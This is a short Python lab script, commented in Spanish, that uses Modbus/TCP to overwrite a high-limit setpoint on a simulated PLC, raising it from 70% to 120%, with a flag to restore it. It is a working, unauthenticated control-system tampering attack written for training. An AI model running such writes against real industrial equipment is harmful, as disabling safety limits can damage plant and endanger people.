"""Ataque de laboratorio contra el PLC simulado. --restaurar deshace el cambio."""
import sys
from pymodbus.client import ModbusTcpClient

valor = 70 if "--restaurar" in sys.argv else 120
r = ModbusTcpClient("172.28.0.10").write_register(2, valor, slave=1)
print("Error" if r.isError() else f"Límite alto cambiado a {valor}%")
